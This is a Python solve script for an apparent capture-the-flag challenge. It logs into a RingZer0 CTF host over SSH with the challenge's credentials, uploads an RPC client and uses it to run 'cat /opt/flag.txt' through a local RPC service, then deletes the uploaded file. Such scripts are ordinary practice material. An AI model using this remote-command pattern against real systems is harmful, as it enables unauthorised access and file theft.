#!/usr/bin/env python3
import pathlib
import shlex
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10182
USER = "rpc"
PASS = "rpc"


def main():
    here = pathlib.Path(__file__).resolve().parent
    client_src = here / "rpc_client.py"
    remote_client = f"/tmp/codex_rpc_client_{int(time.time())}.py"

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASS,
        look_for_keys=False,
        allow_agent=False,
        timeout=15,
        banner_timeout=15,
        auth_timeout=15,
    )
    try:
        sftp = ssh.open_sftp()
        sftp.put(str(client_src), remote_client)
        sftp.close()
        cmd = (
            "tcpport=$(rpcinfo -p 127.0.0.1 | "
            "awk '$1==16782135 && $3==\"tcp\" {print $4; exit}'); "
            f"HOST=127.0.0.1 PORT=$tcpport python3 {shlex.quote(remote_client)} "
            "'cat /opt/flag.txt'; "
            f"rm -f {shlex.quote(remote_client)}"
        )
        stdin, stdout, stderr = ssh.exec_command(cmd, timeout=30)
        out = stdout.read().decode(errors="replace")
        err = stderr.read().decode(errors="replace")
        rc = stdout.channel.recv_exit_status()
        if out:
            print(out, end="")
        if rc != 0:
            print(err, file=sys.stderr, end="")
            return rc
        return 0
    finally:
        ssh.close()


if __name__ == "__main__":
    raise SystemExit(main())
